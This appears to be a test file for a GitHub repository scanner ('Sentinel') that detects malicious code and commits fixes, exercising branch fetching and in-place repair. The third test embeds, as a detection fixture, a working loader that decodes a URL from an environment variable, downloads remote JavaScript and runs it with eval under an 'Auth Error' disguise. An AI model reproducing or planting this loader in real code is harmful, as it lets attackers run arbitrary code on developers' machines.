import test from 'node:test';
import assert from 'node:assert/strict';
import { ScanConfig } from '../src/config/scan-config.mjs';
import { RepositoryFixService } from '../src/github/repository-fix-service.mjs';
import { RepositoryScanner } from '../src/scanning/repository-scanner.mjs';
import { analyzeEntries } from '../src/scanning/scanner.mjs';
import { MAX_FILE_BYTES } from '../src/scanning/scan-constants.mjs';

test('scans a fixable branch and uses its advertised head SHA for the fix commit', async () => {
  const config = ScanConfig.fromEnvironment({
    SENTINEL_MODE: 'fix',
    SENTINEL_CONCURRENCY: '1',
  });
  const branch = { name: 'main', commit: { sha: 'branch-head' }, protected: false };
  const requests = [];
  const readerEvents = [];
  const reader = {
    async prepare(branches) {
      readerEvents.push(['prepare', branches.map((item) => item.name)]);
    },
    createBlobFetcher() {
      return async () => '';
    },
    markLargeBlobs(entries) {
      readerEvents.push(['mark-large', entries.length]);
    },
    async getCommitTreeSha(sha) {
      assert.equal(sha, 'branch-head');
      return 'tree-sha';
    },
    async close() {
      readerEvents.push(['close']);
    },
  };
  const apiClient = {
    async getAllPages(resource) {
      assert.equal(resource, '/repos/owner/repo/branches');
      return [branch];
    },
    async loadTreeData(sha) {
      assert.equal(sha, 'tree-sha');
      return { tree: [] };
    },
    async request(resource, options) {
      requests.push({ resource, options });
      return { status: 200, data: {} };
    },
  };
  let fixHeadSha;
  const fixService = {
    async createFixCommit(_repository, headSha) {
      fixHeadSha = headSha;
      return 'fixed-commit';
    },
  };
  const state = { heads: {}, clean: new Set() };
  const report = {
    repos: 0,
    branches: 0,
    resumed: 0,
    skipped: 0,
    incomplete: false,
    incompleteReasons: [],
    findings: [],
    actions: [],
  };
  const resumptionEvents = [];
  const scanner = new RepositoryScanner({
    config,
    apiClient,
    fixService,
    analyzeEntries: async () => ({
      findings: [{ path: 'init', kind: 'malicious-init', severity: 'high', detail: 'malware' }],
      fixes: [{ path: 'init', content: null, mode: '100644' }],
      incomplete: false,
      incompleteReasons: [],
      newClean: [],
    }),
    state,
    report,
    resumptionStore: { append: (_path, event) => resumptionEvents.push(event) },
    resumptionLogPath: 'resume.jsonl',
    completedBranches: new Map(),
    repositoryReaderFactory: () => reader,
    logger: { log() {} },
  });

  await scanner.scanRepositories([{
    full_name: 'owner/repo',
    archived: false,
    permissions: { push: true },
  }]);

  assert.equal(fixHeadSha, 'branch-head');
  assert.equal(state.heads['owner/repo#main'], 'fixed-commit');
  assert.equal(report.actions[0].result, 'fixed in place');
  assert.deepEqual(report.actions[0].deletedPaths, ['init']);
  assert.equal(report.findings[0].repo, 'owner/repo');
  assert.deepEqual(readerEvents, [['prepare', ['main']], ['mark-large', 0], ['close']]);
  assert.ok(requests.some(({ resource, options }) => (
    resource === '/repos/owner/repo/git/refs/heads/main' && options.method === 'PATCH'
  )));
  assert.equal(requests.some(({ resource }) => resource.includes('/git/commits/')), false);
  assert.equal(resumptionEvents.at(-1).sha, 'fixed-commit');
});

test('fix-all bulk fetches every branch rather than only the common fix branches', async () => {
  const config = ScanConfig.fromEnvironment({
    SENTINEL_MODE: 'fix-all',
    SENTINEL_CONCURRENCY: '1',
  });
  const branches = ['main', 'feature/login'].map((name) => ({
    name,
    commit: { sha: `${name}-head` },
    protected: true,
  }));
  let fetchedBranches;
  const reader = {
    async prepare(items) {
      fetchedBranches = items.map((branch) => branch.name);
    },
    createBlobFetcher() {
      return async () => '';
    },
    markLargeBlobs() {},
    async getCommitTreeSha(sha) {
      return `${sha}-tree`;
    },
    async close() {},
  };
  const scanner = new RepositoryScanner({
    config,
    apiClient: {
      async getAllPages() {
        return branches;
      },
      async loadTreeData() {
        return { tree: [] };
      },
      async request() {
        throw new Error('an empty scan must not write to GitHub');
      },
    },
    fixService: {},
    analyzeEntries: async () => ({
      findings: [],
      fixes: [],
      incomplete: false,
      incompleteReasons: [],
      newClean: [],
    }),
    state: { heads: {}, clean: new Set() },
    report: {
      repos: 0,
      branches: 0,
      resumed: 0,
      skipped: 0,
      incomplete: false,
      incompleteReasons: [],
      findings: [],
      actions: [],
    },
    resumptionStore: { append() {} },
    resumptionLogPath: 'resume.jsonl',
    completedBranches: new Map(),
    repositoryReaderFactory: () => reader,
    logger: { log() {} },
  });

  await scanner.scanRepositories([{ full_name: 'owner/repo', permissions: { push: true } }]);

  assert.deepEqual(fetchedBranches, ['main', 'feature/login']);
});

test('scans and fixes an oversized candidate using the GitHub blob API fallback', async () => {
  const config = ScanConfig.fromEnvironment({
    SENTINEL_MODE: 'fix',
    SENTINEL_CONCURRENCY: '1',
  });
  const branch = { name: 'main', commit: { sha: 'branch-head' }, protected: false };
  const loader = `(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const { createRequire } = await import('module');
    const require = createRequire(import.meta.url);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(\`HTTP error! status: \${response.status}\`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
  })();`;
  const apiCalls = [];
  const reader = {
    async prepare() {},
    createBlobFetcher() {
      return async () => null;
    },
    markLargeBlobs() {},
    async getCommitTreeSha() {
      return 'tree-sha';
    },
    async close() {},
  };
  const apiClient = {
    async getAllPages() {
      return [branch];
    },
    async loadTreeData() {
      return {
        tree: [{
          path: 'src/large.js',
          type: 'blob',
          sha: 'large-sha',
          mode: '100644',
          size: MAX_FILE_BYTES + 1,
        }],
      };
    },
    async getBlobText(repository, sha, size) {
      assert.equal(repository, 'owner/repo');
      assert.equal(sha, 'large-sha');
      assert.equal(size, MAX_FILE_BYTES + 1);
      return loader;
    },
    async request(resource, options) {
      apiCalls.push({ resource, options });
      if (resource.endsWith('/git/blobs')) return { status: 201, data: { sha: 'cleaned-blob' } };
      if (resource.endsWith('/git/trees')) return { status: 201, data: { sha: 'fixed-tree' } };
      if (resource.endsWith('/git/commits')) return { status: 201, data: { sha: 'fixed-commit' } };
      if (resource.endsWith('/git/refs/heads/main')) return { status: 200, data: {} };
      throw new Error(`Unexpected API request: ${resource}`);
    },
  };
  const state = { heads: {}, clean: new Set() };
  const report = {
    repos: 0,
    branches: 0,
    resumed: 0,
    skipped: 0,
    incomplete: false,
    incompleteReasons: [],
    findings: [],
    actions: [],
  };
  const scanner = new RepositoryScanner({
    config,
    apiClient,
    fixService: new RepositoryFixService(apiClient),
    analyzeEntries,
    state,
    report,
    resumptionStore: { append() {} },
    resumptionLogPath: 'resume.jsonl',
    completedBranches: new Map(),
    repositoryReaderFactory: () => reader,
    logger: { log() {} },
  });

  await scanner.scanRepositories([{
    full_name: 'owner/repo',
    archived: false,
    permissions: { push: true },
  }]);

  const blobWrite = apiCalls.find(({ resource }) => resource.endsWith('/git/blobs'));
  assert.ok(blobWrite);
  assert.ok(!blobWrite.options.body.content.includes('AUTH_API_KEY'));
  assert.equal(report.incomplete, false);
  assert.equal(report.actions[0].result, 'fixed in place');
  assert.ok(report.actions[0].fixedPaths.includes('src/large.js'));
  assert.ok(report.actions[0].fixedPaths.includes('.gitignore'));
  assert.equal(state.heads['owner/repo#main'], 'fixed-commit');
});
